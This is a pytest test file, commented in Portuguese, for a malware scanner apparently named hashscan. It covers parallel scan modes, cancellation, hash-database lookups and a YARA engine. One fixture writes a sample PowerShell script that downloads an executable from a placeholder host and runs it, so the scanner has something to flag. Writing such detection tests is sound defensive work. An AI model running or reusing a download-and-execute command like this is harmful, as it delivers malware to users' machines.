import hashlib
import threading

import pytest

from hashscan.cli import main
from hashscan.db import HashDB
from hashscan.parallel import mode_settings, scan_parallel, set_priority
from hashscan.scanner import scan
from hashscan.yara_engine import YaraEngine


@pytest.fixture
def pasta(tmp_path):
    p = tmp_path / "p"
    (p / "sub").mkdir(parents=True)
    for i in range(60):
        (p / "sub" / f"f{i}.txt").write_text(f"arquivo {i}")
    (p / "baixa.ps1").write_text("Invoke-WebRequest https://e.invalid/a -OutFile a.exe\nStart-Process a.exe")
    (p / "plantado.bin").write_bytes(b"conteudo plantado")
    db = tmp_path / "h.db"
    with HashDB(db) as h:
        h.add_many([hashlib.sha256(b"conteudo plantado").hexdigest()], "teste")
    return p, db


def test_modos():
    assert mode_settings("suave", cpu=8) == (1, "low")
    assert mode_settings("equilibrado", cpu=8) == (4, "below")
    assert mode_settings("rapido", cpu=8) == (7, "normal")
    assert mode_settings("rapido", cpu=1) == (1, "normal")
    with pytest.raises(ValueError):
        mode_settings("turbo")


@pytest.mark.parametrize("workers,priority", [(1, "low"), (3, "normal")])
def test_paralelo_igual_ao_sequencial(pasta, workers, priority):
    p, db = pasta
    with HashDB(db) as h:
        seq = scan(p, hash_db=h, yara=YaraEngine())
    par = scan_parallel(p, workers=workers, priority=priority, db_path=db)
    assert [(f.path, f.sha256, f.findings) for f in par.files] == \
           sorted([(f.path, f.sha256, f.findings) for f in seq.files])
    assert sorted(f.path.rsplit("/", 1)[-1].rsplit("\\", 1)[-1] for f in par.flagged) == \
        ["baixa.ps1", "plantado.bin"]
    assert par.cancelled is False


def test_parar_devolve_parcial(pasta, monkeypatch):
    import hashscan.parallel as par
    monkeypatch.setattr(par, "BATCH_FILES", 4)
    p, db = pasta
    stop = threading.Event()
    vistos = []

    def on_file(r):
        vistos.append(r)
        stop.set()

    rep = scan_parallel(p, workers=1, db_path=db, on_file=on_file, stop=stop)
    assert rep.cancelled is True
    assert 1 <= len(rep.files) < 62


def test_base_inexistente_nao_quebra(pasta, tmp_path):
    p, _ = pasta
    rep = scan_parallel(p, workers=2, db_path=tmp_path / "nao-existe.db")
    assert len(rep.flagged) == 1  # só o YARA


def test_prioridade_nao_quebra():
    set_priority("normal")  # não muda nada; só garante que não levanta erro


def test_cli_modo(pasta, capsys):
    p, db = pasta
    assert main(["scan", str(p), "--modo", "suave", "--db", str(db), "-q"]) == 1
    assert main(["scan", str(p), "-j", "2", "--db", str(db), "-q"]) == 1
    assert "62 arquivo(s)" in capsys.readouterr().err
